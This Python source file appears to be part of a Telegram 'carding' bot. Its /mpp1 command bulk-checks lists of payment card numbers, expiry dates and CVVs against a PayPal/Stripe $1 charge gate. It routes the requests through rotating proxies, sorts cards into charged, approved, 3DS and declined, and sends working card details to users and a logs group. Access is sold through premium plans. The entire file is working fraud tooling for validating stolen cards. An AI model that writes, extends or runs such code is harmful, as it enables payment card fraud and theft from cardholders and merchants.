import threading, time, random, io, hashlib, html, asyncio, uuid
from concurrent.futures import ThreadPoolExecutor
import requests
from telethon import Button, events
import config, utils, database as db
from utils import sbold, premium_emoji, format_hit_log, send_hit_log, CC_PATTERN
from Commands.Admin.plan import get_user_plan, PLANS
from .jobs import BUSY_MESSAGE, start_job, finish_job, has_active_job, register_job, clear_job, trigger_stop

MPP1_ACTIVE_JOBS = {}
MPP1_JOB_OWNER = {}
MPP1_SETTINGS = {}
MPP1_RETRY_DATA = {}
MPP1_JOB_LOCK = threading.Lock()
MPP1_ERROR_RETRIES = 5
from Api.paypalstripe1 import check_card

def parse_cards(text):
    cards = []
    for line in text.split('\n'):
        m = CC_PATTERN.search(line)
        if m:
            cards.append(m.groups())
    return cards

def build_progress(total, done, results, start_time, fname, plan_display, uid, stopped=False):
    charged = len(results["charged"])
    approved = len(results["approved"])
    threeds = len(results["3ds"])
    declined = len(results["declined"])
    errors = len(results["error"])
    elapsed = int(time.time() - start_time)
    mins, secs = elapsed // 60, elapsed % 60
    time_str = f"{mins:02d}:{secs:02d}"

    if done >= total or stopped:
        status = "𝗖𝗼𝗺𝗽𝗹𝗲𝘁𝗲𝗱"
    else:
        status = "𝗥𝘂𝗻𝗻𝗶𝗻𝗴..."

    return premium_emoji(
        f"{sbold('Mass PayPal/Stripe $1')}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{sbold('Status')} ➜ {status}\n"
        f"┗ 🐆 {sbold('Progress')} ➜ {done}/{total}\n"
        f"┗ 💎 {sbold('Charged')} ➜ {charged}\n"
        f"┗ ✅ {sbold('Approved')} ➜ {approved}\n"
        f"┗ ❎ {sbold('3DS')}➜ {threeds}\n"
        f"┗ ❌ {sbold('Declined')} ➜ {declined}\n"
        f"┗ ⚠️ {sbold('Errors')} ➜ {errors}\n"
        f"┗ 💫 {sbold('Time')}: {time_str}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{sbold('User:')} <a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]"
    )

def build_result(results, start_time, fname, plan_display, uid):
    charged = len(results["charged"])
    approved = len(results["approved"])
    threeds = len(results["3ds"])
    declined = len(results["declined"])
    errors = len(results["error"])
    elapsed = int(time.time() - start_time)
    mins, secs = elapsed // 60, elapsed % 60
    time_str = f"{mins:02d}:{secs:02d}"

    return (
        f"{sbold('Results')} 🐋\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"┗ 💎 {sbold('Charged')} ➜ {charged}\n"
        f"┗ ✅ {sbold('Approved')} ➜ {approved}\n"
        f"┗ ❎ {sbold('3DS')}➜ {threeds}\n"
        f"┗ ❌ {sbold('Declined')} ➜ {declined}\n"
        f"┗ ⚠️ {sbold('Errors')} ➜ {errors}\n"
        f"┗ 💫 {sbold('Time')}: {time_str}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{sbold('User:')} <a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]"
    )

def bin_lookup(cc):
    bin = cc[:6]
    for attempt in range(config.BIN_RETRY):
        try:
            r = requests.get(f"https://bins.antipublic.cc/bins/{bin}", timeout=10, headers={'User-Agent': 'Mozilla/5.0'})
            if r.status_code == 200:
                d = r.json()
                brand = d.get("brand") or "N/A"
                btype = d.get("type") or "N/A"
                bank = d.get("bank") or "N/A"
                if isinstance(bank, dict):
                    bank = bank.get("name") or "N/A"
                country = d.get("country_name") or "N/A"
                if isinstance(country, dict):
                    country = country.get("name") or "N/A"
                level = d.get("level") or "N/A"
                flag = d.get("country_flag") or ""
                if brand != "N/A" or bank != "N/A":
                    return brand, btype, bank, country, level, flag
        except:
            pass
        time.sleep(0.3)
    return "N/A", "N/A", "N/A", "N/A", "N/A", ""

def build_file(results):
    lines = []
    for category in ("charged", "approved", "3ds", "declined", "error"):
        if not results[category]:
            continue
        label = category.upper()
        if category == "3ds":
            label = "3DS"
        if category == "error":
            label = "ERRORS"
        lines.append(f"{label}:")
        for item in results[category]:
            lines.append(f"{item[0]}|{item[1]}|{item[2]}|{item[3]} - {item[4]}")
        lines.append("")
    return "\n".join(lines)

def mst_settings_text_and_markup(setup_id):
    s = MPP1_SETTINGS.get(setup_id, {})
    filters = s.get("filters", {"charged": False, "approved": False, "3ds": False})
    row1 = []
    for label, key in [("𝗖𝗵𝗮𝗿𝗴𝗲𝗱", "charged"), ("𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱", "approved")]:
        selected = filters.get(key, False)
        row1.append(Button.inline(label, f"mpp1f_{setup_id}_{key}", style='success' if selected else 'danger'))
    row2 = []
    selected3 = filters.get("3ds", False)
    row2.append(Button.inline("𝟯𝗗𝗦", f"mpp1f_{setup_id}_3ds", style='success' if selected3 else 'danger'))
    mk = [row1, row2, [Button.inline(sbold('Start'), f"mpp1start_{setup_id}", style='success')]]
    text = f"{sbold('Mass PayPal/Stripe $1')}\n━━━━━━━━━━━━━━━━━━━━\n{sbold('Select what to keep, then tap Start')}"
    return text, mk

def register(client):
    @client.on(events.NewMessage(pattern=r'^/mpp1(\s|$|@)'))
    async def mst_command(event):
        uid = event.sender_id
        if not utils.is_authorized(event):
            return
        if not await utils.require_membership(client, event):
            return
        if utils.is_banned(uid):
            await event.reply("𝗬𝗼𝘂 𝗮𝗿𝗲 𝗕𝗮𝗻𝗻𝗲𝗱 𝗳𝗿𝗼𝗺 𝘂𝘀𝗶𝗻𝗴 𝘁𝗵𝗶𝘀 𝗯𝗼𝘁!")
            return
        if not utils.is_admin(uid) and not utils.is_premium(uid):
            await event.reply(utils.premium_emoji(
                "𝙋𝙧𝙚𝙢𝙞𝙪𝙢 𝙊𝙣𝙡𝙮 👻\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "╰ 𝙏𝙝𝙞𝙨 𝙘𝙤𝙢𝙢𝙖𝙣𝙙 𝙧𝙚𝙦𝙪𝙞𝙧𝙚𝙨 𝙖 𝙋𝙧𝙚𝙢𝙞𝙪𝙢 𝙥𝙡𝙖𝙣.\n"
                "╰ 𝘽𝙪𝙮 𝙋𝙧𝙚𝙢𝙞𝙪𝙢 𝙋𝙡𝙖𝙣"
            ), parse_mode='html')
            return
        utils.add_user(uid)

        if has_active_job(uid):
            await event.reply(BUSY_MESSAGE)
            return

        if db.get_user_proxy_count(uid) == 0:
            await event.reply(utils.premium_emoji(
                "𝗡𝗼 𝗣𝗿𝗼𝘅𝗶𝗲𝘀 ⚠️\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "╰ 𝙋𝙡𝙚𝙖𝙨𝙚 𝙖𝙙𝙙 𝙮𝙤𝙪𝙧 𝙥𝙧𝙤𝙭𝙞𝙚𝙨 𝙛𝙞𝙧𝙨𝙩\n"
                "╰ 𝙐𝙨𝙚: /proxy add"
            ), parse_mode='html')
            return

        cards = []
        if event.is_reply:
            replied = await event.get_reply_message()
            if replied.document:
                try:
                    file_bytes = await client.download_media(replied.document, bytes)
                    cards = parse_cards(file_bytes.decode('utf-8'))
                except:
                    pass
            elif replied.text:
                cards = parse_cards(replied.text)

        if not cards:
            await event.reply((
                "𝗨𝘀𝗮𝗴𝗲\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "┗ /mpp1 (reply to a file or message with cards)\n\n"
                "𝗙𝗼𝗿𝗺𝗮𝘁: cc|mm|yy|cvv (one per line)"
            ))
            return

        plan_type, plan_name, _, cc_limit = get_user_plan(uid)
        if cc_limit and len(cards) > cc_limit:
            await event.reply(utils.premium_emoji(
                "𝗖𝗖 𝗟𝗶𝗺𝗶𝘁\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"╰ 𝙁𝙤𝙪𝙣𝙙 {len(cards)} 𝘾𝘾𝙨 𝙞𝙣 𝙛𝙞𝙡𝙚\n"
                f"╰ 𝙋𝙧𝙤𝙘𝙚𝙨𝙨𝙞𝙣𝙜 𝙤𝙣𝙡𝙮 𝙛𝙞𝙧𝙨𝙩 {cc_limit} 𝘾𝘾𝙨 (𝙮𝙤𝙪𝙧 𝙡𝙞𝙢𝙞𝙩)\n"
                f"╰ {cc_limit} 𝘾𝘾𝙨 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙘𝙝𝙚𝙘𝙠𝙚𝙙"
            ), parse_mode='html')
            cards = cards[:cc_limit]

        plan_type, plan_name, _, _ = get_user_plan(uid)
        plan_display = sbold(plan_type.upper()) if plan_type else sbold('FREE')
        fname = (event.sender.first_name or "").replace('[', '').replace(']', '')

        setup_id = uuid.uuid4().hex[:10]; MPP1_SETTINGS[setup_id] = {
            "filters": {"charged": False, "approved": False, "3ds": False},
            "cards": cards, "fname": fname, "plan_display": plan_display,
            "chat_id": event.chat_id, "uid": uid
        }
        text, mk = mst_settings_text_and_markup(setup_id)
        await event.reply(text, buttons=mk, parse_mode='html')

    @client.on(events.CallbackQuery(pattern=b'^mpp1f_'))
    async def cb_mst_filter(event):
        uid = event.sender_id
        parts = event.data.decode().split("_", 2)
        setup_id = parts[1] if len(parts) >= 3 else ""
        key = parts[2] if len(parts) >= 3 else ""
        s = MPP1_SETTINGS.get(setup_id)
        if not s:
            await event.answer("Session expired", alert=True)
            return
        if s.get("uid") != uid:
            await event.answer("𝗡𝗼𝘁 𝘆𝗼𝘂𝗿 𝘀𝗲𝘀𝘀𝗶𝗼𝗻!", alert=True)
            return
        s["filters"][key] = not s["filters"].get(key, False)
        _, markups = mst_settings_text_and_markup(setup_id)
        await event.answer()
        try:
            await client.edit_message(event.chat_id, event.message_id, buttons=markups)
        except:
            pass

    @client.on(events.CallbackQuery(pattern=b'^mpp1start_'))
    async def cb_mst_start(event):
        uid = event.sender_id
        setup_id = event.data.decode().split("_", 1)[1] if "_" in event.data.decode() else ""
        s = MPP1_SETTINGS.pop(setup_id, None)
        if not s:
            await event.answer("Session expired", alert=True)
            return
        if s.get("uid") != uid:
            MPP1_SETTINGS[setup_id] = s
            await event.answer("𝗡𝗼𝘁 𝘆𝗼𝘂𝗿 𝘀𝗲𝘀𝘀𝗶𝗼𝗻!", alert=True)
            return
        if has_active_job(uid):
            MPP1_SETTINGS[setup_id] = s
            await event.answer(BUSY_MESSAGE, alert=True)
            return
        filters = s.get("filters", {})
        if not any(filters.values()):
            MPP1_SETTINGS[setup_id] = s
            await event.answer("𝗧𝗶𝗰𝗸 𝗮𝘁 𝗹𝗲𝗮𝘀𝘁 𝗼𝗻𝗲: 𝗖𝗵𝗮𝗿𝗴𝗲𝗱, 𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱, 𝗼𝗿 𝟯𝗗𝗦", alert=True)
            return
        if db.get_user_proxy_count(uid) == 0:
            MPP1_SETTINGS[setup_id] = s
            await event.answer("No proxies! Add proxies first with /proxy add", alert=True)
            return
        await event.answer()

        cards = s["cards"]
        fname = s["fname"]
        plan_display = s["plan_display"]

        total = len(cards)
        results = {"charged": [], "approved": [], "3ds": [], "declined": [], "error": []}
        job_id = hashlib.md5(str(time.time()).encode()).hexdigest()[:8].upper()
        with MPP1_JOB_LOCK:
            if not start_job(uid, "mpp1", job_id):
                MPP1_SETTINGS[setup_id] = s
                await event.answer(BUSY_MESSAGE, alert=True)
                return
            MPP1_ACTIVE_JOBS[job_id] = True
            MPP1_JOB_OWNER[job_id] = uid
        start_time = time.time()

        stop_kb = [[Button.inline("𝗦𝗧𝗢𝗣", f"mpp1stop_{job_id}", style='danger')]]

        try:
            await client.edit_message(event.chat_id, event.message_id,
                build_progress(total, 0, results, start_time, fname, plan_display, uid),
                buttons=stop_kb, parse_mode='html')
            status_msg_id = event.message_id
        except:
            status_msg = await client.send_message(event.chat_id,
                build_progress(total, 0, results, start_time, fname, plan_display, uid),
                buttons=stop_kb, parse_mode='html')
            status_msg_id = status_msg.id

        WORKERS = config.WORKERS
        results_lock = threading.Lock()
        progress_idx = [0]
        loop = asyncio.get_event_loop()
        edit_seq = [0]

        def process_one(cc, mes, ano, cvv):
            if not MPP1_ACTIVE_JOBS.get(job_id):
                return
            full_card = f"{cc}|{mes}|{ano}|{cvv}"
            best_data = None
            for retry in range(MPP1_ERROR_RETRIES + 1):
                if not MPP1_ACTIVE_JOBS.get(job_id):
                    return
                _, proxy_raw = utils.get_proxy_dict()
                if not proxy_raw:
                    continue
                data = check_card(full_card, proxy_raw)
                utils.release_proxy(proxy_raw)
                clean_resp = data.get("Response", "UNKNOWN")
                rl = clean_resp.lower()
                is_err = any(kw in rl for kw in ["error", "proxy", "connect", "ssl", "openssl", "timeout", "connection"])
                if is_err and retry < MPP1_ERROR_RETRIES:
                    time.sleep(1)
                    continue
                best_data = data
                break
            if best_data is None:
                best_data = {"Response": "ERROR", "Gate": "PayPal/Stripe $1", "Charged": "False", "Approved": "False", "Price": "1.00"}
            data = best_data
            clean = data.get("Response", "UNKNOWN")
            gateway_val = data.get("Gate", "PayPal/Stripe $1")
            price_val = data.get("Price", "1.00")
            rl = clean.lower()
            if not MPP1_ACTIVE_JOBS.get(job_id):
                return

            charged_field = data.get("Charged", "False")
            approved_field = data.get("Approved", "False")

            if charged_field == "True":
                with results_lock:
                    results["charged"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
                db.incr_stat("charged")
                db.incr_user_stat(uid, "charged")
                brand, btype, bank, country, level, flag = bin_lookup(cc)
                level_str = f" | {level.upper()}" if level and level not in ("N/A", "/", "UNKNOWN", "") else ""
                hit_text = (
                    f"{sbold('CHARGED')} 💎\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('Card')}: <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
                    f"{sbold('Response')}: {sbold(html.escape(clean))}\n"
                    f"{sbold('Gateway')}: {sbold(html.escape(gateway_val))}\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('BIN')}: {sbold(f'{brand.upper()} | {btype.upper()}{level_str}')}\n"
                    f"{sbold('Bank')}: {sbold(bank)}\n"
                    f"{sbold('Country')}: {sbold(country)} {flag}\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('User')}: <a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]"
                )
                if filters.get("charged"):
                    try:
                        asyncio.run_coroutine_threadsafe(
                            client.send_message(uid, premium_emoji(hit_text), parse_mode='html'), loop).result()
                    except:
                        pass
                try:
                    log_text = format_hit_log(gateway_val, clean, price_val, f"<a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]", "💎", "CHARGED")
                    asyncio.run_coroutine_threadsafe(send_hit_log(client, log_text), loop).result()
                except:
                    pass
                try:
                    asyncio.run_coroutine_threadsafe(
                        client.send_message(config.LOGS_GROUP, premium_emoji(hit_text), parse_mode='html'), loop).result()
                except:
                    pass

            elif approved_field == "True" or any(kw in rl for kw in ["insufficient", "incorrect_cvc", "incorrect_zip"]):
                with results_lock:
                    results["approved"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
                db.incr_stat("approved")
                db.incr_user_stat(uid, "approved")
                brand, btype, bank, country, level, flag = bin_lookup(cc)
                level_str = f" | {level.upper()}" if level and level not in ("N/A", "/", "UNKNOWN", "") else ""
                hit_text = (
                    f"{sbold('APPROVED')} ✅\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('Card')}: <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
                    f"{sbold('Response')}: {sbold(html.escape(clean))}\n"
                    f"{sbold('Gateway')}: {sbold(html.escape(gateway_val))}\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('BIN')}: {sbold(f'{brand.upper()} | {btype.upper()}{level_str}')}\n"
                    f"{sbold('Bank')}: {sbold(bank)}\n"
                    f"{sbold('Country')}: {sbold(country)} {flag}\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('User')}: <a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]"
                )
                if filters.get("approved"):
                    try:
                        asyncio.run_coroutine_threadsafe(
                            client.send_message(uid, premium_emoji(hit_text), parse_mode='html'), loop).result()
                    except:
                        pass
                try:
                    log_text = format_hit_log(gateway_val, clean, price_val, f"<a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]", "✅", "APPROVED")
                    asyncio.run_coroutine_threadsafe(send_hit_log(client, log_text), loop).result()
                except:
                    pass

            elif "3d" in rl or "requires_action" in rl:
                with results_lock:
                    results["3ds"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
                db.incr_stat("3ds")
                brand, btype, bank, country, level, flag = bin_lookup(cc)
                level_str = f" | {level.upper()}" if level and level not in ("N/A", "/", "UNKNOWN", "") else ""
                hit_text = (
                    f"{sbold('3DS')} ⚡️\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('Card')}: <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
                    f"{sbold('Response')}: {sbold(html.escape(clean))}\n"
                    f"{sbold('Gateway')}: {sbold(html.escape(gateway_val))}\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('BIN')}: {sbold(f'{brand.upper()} | {btype.upper()}{level_str}')}\n"
                    f"{sbold('Bank')}: {sbold(bank)}\n"
                    f"{sbold('Country')}: {sbold(country)} {flag}\n"
                    f"━━━━━━━━━━━━━━━━━\n"
                    f"{sbold('User')}: <a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]"
                )
                if filters.get("3ds"):
                    try:
                        asyncio.run_coroutine_threadsafe(
                            client.send_message(uid, premium_emoji(hit_text), parse_mode='html'), loop).result()
                    except:
                        pass
                try:
                    log_text = format_hit_log(gateway_val, clean, price_val, f"<a href=\"tg://user?id={uid}\">{html.escape(sbold(fname))}</a> [{plan_display}]", "⚡️", "3DS")
                    asyncio.run_coroutine_threadsafe(send_hit_log(client, log_text), loop).result()
                except:
                    pass

            elif "declined" in rl or "card_declined" in rl:
                with results_lock:
                    results["declined"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
                db.incr_stat("declined")
            else:
                with results_lock:
                    results["error"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))

            with results_lock:
                progress_idx[0] += 1
                done = progress_idx[0]

            if MPP1_ACTIVE_JOBS.get(job_id) and (done % 5 == 0 or done == total):
                async def _edit():
                    if done > edit_seq[0]:
                        edit_seq[0] = done
                        await client.edit_message(event.chat_id, status_msg_id,
                            build_progress(total, done, results, start_time, fname, plan_display, uid),
                            buttons=stop_kb, parse_mode='html')
                try:
                    asyncio.run_coroutine_threadsafe(_edit(), loop).result()
                except:
                    pass

        finalized = [False]
        fin_lock = threading.Lock()

        def finalize():
            with fin_lock:
                if finalized[0]:
                    return
                finalized[0] = True
            with MPP1_JOB_LOCK:
                MPP1_ACTIVE_JOBS[job_id] = False
                MPP1_ACTIVE_JOBS.pop(job_id, None)
                MPP1_JOB_OWNER.pop(job_id, None)
            finish_job(uid, "mpp1", job_id)
            clear_job(job_id)
            for cat in ["charged", "approved", "3ds"]:
                if not filters.get(cat):
                    results[cat] = []
            done = progress_idx[0]
            async def _edit_final():
                if done >= edit_seq[0]:
                    edit_seq[0] = done
                    await client.edit_message(event.chat_id, status_msg_id,
                        build_progress(total, done, results, start_time, fname, plan_display, uid, stopped=True),
                        parse_mode='html')
            try:
                asyncio.run_coroutine_threadsafe(_edit_final(), loop).result()
            except:
                pass
            time.sleep(0.5)
            file_content = build_file(results)
            file_bio = io.BytesIO(file_content.encode('utf-8'))
            file_bio.name = "Results.txt"
            try:
                asyncio.run_coroutine_threadsafe(
                    client.send_file(event.chat_id, file_bio,
                        caption=premium_emoji(build_result(results, start_time, fname, plan_display, uid)),
                        parse_mode='html'),
                    loop).result()
            except:
                pass
            if results["error"]:
                retry_id = hashlib.md5(str(time.time()).encode()).hexdigest()[:8].upper()
                MPP1_RETRY_DATA[retry_id] = {
                    "cards": [(e[0], e[1], e[2], e[3]) for e in results["error"]],
                    "notify": filters,
                    "fname": fname,
                    "plan_display": plan_display,
                    "chat_id": event.chat_id,
                    "uid": uid
                }
                retry_kb = [[Button.inline("𝗥𝗲𝘁𝗿𝘆 𝗘𝗿𝗿𝗼𝗿𝘀", f"mpp1retry_{retry_id}", style='primary')]]
                try:
                    asyncio.run_coroutine_threadsafe(
                        client.edit_message(event.chat_id, status_msg_id,
                            build_progress(total, done, results, start_time, fname, plan_display, uid, stopped=True),
                            buttons=retry_kb, parse_mode='html'), loop).result()
                except:
                    pass

        def worker():
            pool = ThreadPoolExecutor(max_workers=WORKERS)
            register_job(job_id, pool, finalize)
            try:
                futures = []
                for (cc, mes, ano, cvv) in cards:
                    if not MPP1_ACTIVE_JOBS.get(job_id):
                        break
                    futures.append(pool.submit(process_one, cc, mes, ano, cvv))
                for f in futures:
                    if not MPP1_ACTIVE_JOBS.get(job_id):
                        break
                    try:
                        f.result()
                    except:
                        pass
            finally:
                try:
                    pool.shutdown(wait=False, cancel_futures=True)
                except:
                    pass
                finalize()

        t = threading.Thread(target=worker, daemon=True)
        t.start()

    @client.on(events.CallbackQuery(pattern=b'^mpp1stop_'))
    async def cb_mst_stop(event):
        job_id = event.data.decode()[8:]
        uid = event.sender_id
        if job_id not in MPP1_ACTIVE_JOBS:
            await event.answer("𝗝𝗼𝗯 𝗮𝗹𝗿𝗲𝗮𝗱𝘆 𝗳𝗶𝗻𝗶𝘀𝗵𝗲𝗱!", alert=True)
            return
        if MPP1_JOB_OWNER.get(job_id) != uid:
            await event.answer("𝗡𝗼𝘁 𝘆𝗼𝘂𝗿 𝗷𝗼𝗯!", alert=True)
            return
        with MPP1_JOB_LOCK:
            MPP1_ACTIVE_JOBS[job_id] = False
        await event.answer("𝗦𝘁𝗼𝗽𝗽𝗲𝗱!")
        trigger_stop(job_id)

    @client.on(events.CallbackQuery(pattern=b'^mpp1retry_'))
    async def cb_mst_retry(event):
        retry_id = event.data.decode()[9:]
        data = MPP1_RETRY_DATA.pop(retry_id, None)
        if not data:
            await event.answer("Retry session expired", alert=True)
            return
        uid = data["uid"]
        if has_active_job(uid):
            MPP1_RETRY_DATA[retry_id] = data
            await event.answer(BUSY_MESSAGE, alert=True)
            return
        await event.answer("𝗥𝗲𝘁𝗿𝘆𝗶𝗻𝗴...")
        cards = data["cards"]
        filters = data["notify"]
        fname = data["fname"]
        plan_display = data["plan_display"]

        total = len(cards)
        results = {"charged": [], "approved": [], "3ds": [], "declined": [], "error": []}
        job_id = hashlib.md5(str(time.time()).encode()).hexdigest()[:8].upper()
        with MPP1_JOB_LOCK:
            if not start_job(uid, "mpp1", job_id):
                MPP1_RETRY_DATA[retry_id] = data
                await event.answer(BUSY_MESSAGE, alert=True)
                return
            MPP1_ACTIVE_JOBS[job_id] = True
            MPP1_JOB_OWNER[job_id] = uid
        start_time = time.time()

        stop_kb = [[Button.inline("𝗦𝗧𝗢𝗣", f"mpp1stop_{job_id}", style='danger')]]
        status_msg = await client.send_message(event.chat_id,
            build_progress(total, 0, results, start_time, fname, plan_display, uid),
            buttons=stop_kb, parse_mode='html')
        status_msg_id = status_msg.id

        WORKERS = config.WORKERS
        results_lock = threading.Lock()
        progress_idx = [0]
        loop = asyncio.get_event_loop()
        edit_seq = [0]

        def process_one(cc, mes, ano, cvv):
            if not MPP1_ACTIVE_JOBS.get(job_id):
                return
            full_card = f"{cc}|{mes}|{ano}|{cvv}"
            _, proxy_raw = utils.get_proxy_dict()
            if not proxy_raw:
                return
            data = check_card(full_card, proxy_raw)
            utils.release_proxy(proxy_raw)
            clean = data.get("Response", "UNKNOWN")
            gateway_val = data.get("Gate", "PayPal/Stripe $1")
            price_val = data.get("Price", "1.00")
            rl = clean.lower()
            charged_field = data.get("Charged", "False")
            approved_field = data.get("Approved", "False")

            if charged_field == "True":
                with results_lock:
                    results["charged"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
            elif approved_field == "True" or any(kw in rl for kw in ["insufficient", "incorrect_cvc"]):
                with results_lock:
                    results["approved"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
            elif "3d" in rl or "requires_action" in rl:
                with results_lock:
                    results["3ds"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
            elif "declined" in rl:
                with results_lock:
                    results["declined"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
            else:
                with results_lock:
                    results["error"].append((cc, mes, ano, cvv, clean, gateway_val, "", price_val))
            with results_lock:
                progress_idx[0] += 1

        finalized = [False]
        fin_lock = threading.Lock()

        def finalize():
            with fin_lock:
                if finalized[0]:
                    return
                finalized[0] = True
            with MPP1_JOB_LOCK:
                MPP1_ACTIVE_JOBS[job_id] = False
                MPP1_ACTIVE_JOBS.pop(job_id, None)
                MPP1_JOB_OWNER.pop(job_id, None)
            finish_job(uid, "mpp1", job_id)
            clear_job(job_id)
            done = progress_idx[0]
            async def _edit_final():
                await client.edit_message(event.chat_id, status_msg_id,
                    build_progress(total, done, results, start_time, fname, plan_display, uid, stopped=True),
                    parse_mode='html')
            try:
                asyncio.run_coroutine_threadsafe(_edit_final(), loop).result()
            except:
                pass
            time.sleep(0.5)
            file_content = build_file(results)
            file_bio = io.BytesIO(file_content.encode('utf-8'))
            file_bio.name = "Results.txt"
            try:
                asyncio.run_coroutine_threadsafe(
                    client.send_file(event.chat_id, file_bio,
                        caption=premium_emoji(build_result(results, start_time, fname, plan_display, uid)),
                        parse_mode='html'), loop).result()
            except:
                pass

        def worker():
            pool = ThreadPoolExecutor(max_workers=WORKERS)
            register_job(job_id, pool, finalize)
            try:
                futures = []
                for (cc, mes, ano, cvv) in cards:
                    if not MPP1_ACTIVE_JOBS.get(job_id):
                        break
                    futures.append(pool.submit(process_one, cc, mes, ano, cvv))
                for f in futures:
                    if not MPP1_ACTIVE_JOBS.get(job_id):
                        break
                    try:
                        f.result()
                    except:
                        pass
            finally:
                try:
                    pool.shutdown(wait=False, cancel_futures=True)
                except:
                    pass
                finalize()

        t = threading.Thread(target=worker, daemon=True)
        t.start()
